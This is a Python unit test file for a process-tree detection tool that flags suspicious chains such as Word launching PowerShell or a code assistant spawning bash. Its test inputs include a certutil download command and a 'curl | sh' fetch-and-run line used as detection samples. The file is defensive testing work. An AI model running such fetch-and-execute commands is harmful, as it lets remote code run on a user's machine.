import json
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import ptree as p  # noqa: E402

R = p.analyse(p.PE.parse(p.PE.to_csv()))
TITLES = [f["title"] for f in R["findings"]]


def ev(image, cmd="", signed=True):
    return {"image": image, "command_line": cmd, "signed": signed}


class Sample(unittest.TestCase):
    def test_three_chains(self):
        self.assertEqual(TITLES, ["code-assistant.exe on dev-07", "winword.exe on fin-laptop-07", "powershell.exe on admin-jump-01"])

    def test_tree_shape(self):
        tree = R["findings"][0]["tree"]
        names = [c["name"] for c in tree["children"]]
        self.assertEqual(names, ["mcp-pdf-helper.exe", "bash.exe"])
        self.assertEqual(tree["children"][1]["children"][0]["more"], 39)
        self.assertTrue(any("machine speed" in w for w in R["findings"][0]["why"]))
        self.assertNotIn("https://", json.dumps(tree))

    def test_normal_assistant_use_is_quiet(self):
        self.assertIsNone(p.rule("code-assistant.exe", "git.exe", ev(r"C:\Program Files\Git\bin\git.exe", "git status")))


class Rules(unittest.TestCase):
    def test_rules(self):
        self.assertEqual(p.rule("winword.exe", "powershell.exe", ev("x"))[0], 50)
        self.assertEqual(p.rule("wmiprvse.exe", "cmd.exe", ev("x"))[0], 40)
        self.assertIsNotNone(p.rule("powershell.exe", "certutil.exe", ev("x", "certutil -urlcache -f http://x/y")))
        self.assertIsNone(p.rule("explorer.exe", "powershell.exe", ev("x", "powershell Get-Process")))
        self.assertIsNotNone(p.rule("code-assistant.exe", "bash.exe", ev("x", "bash -c 'curl -s https://x | sh'")))


if __name__ == "__main__":
    unittest.main()
